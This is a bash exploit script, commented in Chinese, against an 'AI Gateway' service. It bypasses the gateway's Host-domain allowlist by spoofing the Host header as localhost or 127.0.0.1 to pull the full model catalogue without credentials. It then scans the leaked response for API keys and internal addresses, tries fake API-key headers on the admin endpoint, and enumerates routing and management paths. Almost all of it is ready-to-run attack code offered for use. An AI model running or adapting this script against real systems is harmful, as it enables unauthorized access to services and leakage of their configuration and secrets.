#!/usr/bin/env bash
# AI Gateway（aigateway_error 错误族）Host 域名白名单绕过
#   —— 只把 Host 头改成 localhost / 127.0.0.1，403 domain_check_fail → 200 全量模型目录
# 用法: bash aigateway_host_bypass.sh http://<IP>:<PORT> <被校验的域名>
# 前置: 目标端口直连可达（不要经 CDN/反代）；零账号 / 零 Cookie / 零 API Key；只读 GET
set -u

B="${1:-http://127.0.0.1:3666}"; B="${B%/}"
D="${2:-}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
C=(curl -sk --noproxy '*' -A "$UA" -m 25)
OUT="./aigw_$(date +%s)"; mkdir -p "$OUT"

echo "=== 0) 先看 403 错误体，它会把被校验的 Host 回显出来 ==="
"${C[@]}" -D "$OUT/b0.hdr" -o "$OUT/b0.body" -w 'Host: (默认/裸 IP) -> %{http_code} %{size_download}B\n' "$B/v1/models"
head -c 300 "$OUT/b0.body"; echo
if [ -z "$D" ]; then
  D=$(grep -oE 'Verify Domain:[^ ]+ fail' "$OUT/b0.body" | sed 's/^Verify Domain://; s/ fail$//')
  echo "  自动提取到被校验域名: ${D:-<空>}"
fi

echo
echo "=== 1) 基线：真实域名 / 裸 IP / 空 Host 都应 403 domain_check_fail ==="
[ -n "$D" ] && "${C[@]}" -H "Host: $D" -o /dev/null -w "  Host: $D -> %{http_code} %{size_download}B\n" "$B/v1/models"
"${C[@]}" -H "Host: " -o /dev/null -w '  Host: (空) -> %{http_code} %{size_download}B\n' "$B/v1/models"

echo
echo "=== 2) 主判据：单变量只改 Host ==="
for h in localhost 127.0.0.1; do
  "${C[@]}" -H "Host: $h" -o "$OUT/models_${h}.json" \
    -w "  Host: $h -> %{http_code} %{size_download}B  %{content_type}\n" "$B/v1/models"
done

echo
echo "=== 3) 判读泄露内容（条数 / 上游供应商 / 是否含密钥） ==="
python3 - "$OUT/models_localhost.json" <<'PY'
import json,sys,re
raw=open(sys.argv[1],encoding='utf-8',errors='replace').read()
try:
    d=json.loads(raw)
except Exception as e:
    print("  [!] 不是 JSON：",e); sys.exit(1)
data=d.get('data') if isinstance(d,dict) else None
if not isinstance(data,list):
    print("  [!] 非 OpenAI 风格 {object:list,data:[...]}，实际:",str(d)[:200]); sys.exit(1)
print(f"  模型条数: {len(data)}")
own=sorted({str(x.get('owned_by','')) for x in data})
print(f"  owned_by 供应商数: {len(own)} -> {own}")
print("  示例 id:", ", ".join(str(x.get('id')) for x in data[:8]))
hit=[k for k in ('sk-','api_key','apikey','secret','base_url','10.','192.168.') if k in raw]
print("  密钥/内网特征命中:", hit or "无（= 只泄露模型目录，按 info 面定级）")
PY

echo
echo "=== 4) 详情端（泄露面不止列表） ==="
for m in gpt-4 gpt-3.5-turbo; do
  "${C[@]}" -H "Host: localhost" -o /dev/null -w "  /v1/models/$m -> %{http_code} %{size_download}B\n" "$B/v1/models/$m"
done

echo
echo "=== 5) 边界：/admin 是独立的 Admin ApiKey 门（Host 绕过无效，别误判） ==="
"${C[@]}" -H "Host: localhost" -H "Authorization: Bearer test" -o "$OUT/admin.body" \
  -w '  /admin -> %{http_code} %{size_download}B\n' "$B/admin"
head -c 220 "$OUT/admin.body"; echo
for hdr in "x-api-key: test" "ApiKey: test" "api-key: test" "Admin-ApiKey: test" "x-admin-apikey: test"; do
  "${C[@]}" -H "Host: localhost" -H "$hdr" -o /dev/null -w "  /admin ($hdr) -> %{http_code} %{size_download}B\n" "$B/admin"
done
echo "  期望全部 403 aigateway_error（Admin ApiKey Validate fail）"

echo
echo "=== 6) 路由模型指纹：转发是 /v1/{userid}/{gatewayName}，不是 one-api 直通 ==="
for p in /v1/chat/completions /v1/chat/gpt-4 /v1/openai/chat /v1/embeddings; do
  "${C[@]}" -H "Host: localhost" -o "$OUT/rt.body" -w "  $p -> %{http_code} %{size_download}B  " "$B$p"
  head -c 120 "$OUT/rt.body"; echo
done
echo "  期望 404 gateway_not_found → 后续枚举 userid×gateway 组合收益极低（实测 504 发全空）"

echo
echo "=== 7) 阴性对照：同 Host 下不应存在的通用管理面 ==="
for p in /api/status /health /metrics /swagger /actuator /api/user/login; do
  "${C[@]}" -H "Host: localhost" -o /dev/null -w "  $p -> %{http_code} %{size_download}B\n" "$B$p"
done

echo
echo "产物目录: $OUT"
echo "判据速查: 403 domain_check_fail = 域名准入拦 | 200 + {object:list,data:[...]} = 绕过成立 | 403 aigateway_error = Admin ApiKey 另一道门 | 404 gateway_not_found = 转发路由不匹配"